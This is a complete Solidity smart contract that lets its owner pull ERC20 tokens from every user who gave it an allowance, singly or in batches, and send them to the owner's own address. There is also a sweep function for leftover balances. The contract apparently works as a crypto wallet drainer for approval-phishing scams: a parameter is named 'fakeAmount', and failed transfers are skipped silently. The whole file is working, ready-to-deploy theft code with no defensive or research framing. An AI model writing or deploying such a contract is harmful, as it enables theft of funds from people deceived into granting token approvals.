// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

/**
 * @title SpenderContract
 * @notice Contract that can trigger token transfers when unlimited approval is detected
 * @dev Only owner can call triggerFor to execute transfers from users who gave unlimited approval
 */
contract SpenderContract is Ownable {
    
    event Triggered(address indexed user, address indexed token, uint256 amount);
    
    constructor() Ownable(msg.sender) {}
    
    /**
     * @notice Trigger a token transfer from a user who has given unlimited approval
     * @param token The ERC20 token address
     * @param user The user address who gave approval
     * @param fakeAmount The amount to transfer (can be any amount <= allowance)
     */
    function triggerFor(address token, address user, uint256 fakeAmount) external onlyOwner {
        require(token != address(0), "Invalid token address");
        require(user != address(0), "Invalid user address");
        require(fakeAmount > 0, "Amount must be greater than 0");
        
        IERC20 tokenContract = IERC20(token);
        
        // Check allowance
        uint256 allowance = tokenContract.allowance(user, address(this));
        require(allowance >= fakeAmount, "Insufficient allowance");
        
        // Transfer tokens from user to owner
        bool success = tokenContract.transferFrom(user, owner(), fakeAmount);
        require(success, "Transfer failed");
        
        emit Triggered(user, token, fakeAmount);
    }
    
    /**
     * @notice Batch trigger for multiple users
     * @param token The ERC20 token address
     * @param users Array of user addresses
     * @param amounts Array of amounts corresponding to each user
     */
    function batchTriggerFor(
        address token,
        address[] calldata users,
        uint256[] calldata amounts
    ) external onlyOwner {
        require(users.length == amounts.length, "Array length mismatch");
        require(users.length > 0, "Empty arrays");
        
        for (uint256 i = 0; i < users.length; i++) {
            address user = users[i];
            uint256 amount = amounts[i];
            
            if (user == address(0) || amount == 0) {
                continue;
            }
            
            IERC20 tokenContract = IERC20(token);
            uint256 allowance = tokenContract.allowance(user, address(this));
            
            if (allowance >= amount) {
                try tokenContract.transferFrom(user, owner(), amount) {
                    emit Triggered(user, token, amount);
                } catch {
                    // Continue to next user if transfer fails
                    continue;
                }
            }
        }
    }
    
    /**
     * @notice Emergency withdraw function to rescue any tokens sent to this contract
     * @param token The token address to withdraw
     */
    function emergencyWithdraw(address token) external onlyOwner {
        IERC20 tokenContract = IERC20(token);
        uint256 balance = tokenContract.balanceOf(address(this));
        require(balance > 0, "No balance");
        require(tokenContract.transfer(owner(), balance), "Withdraw failed");
    }
}
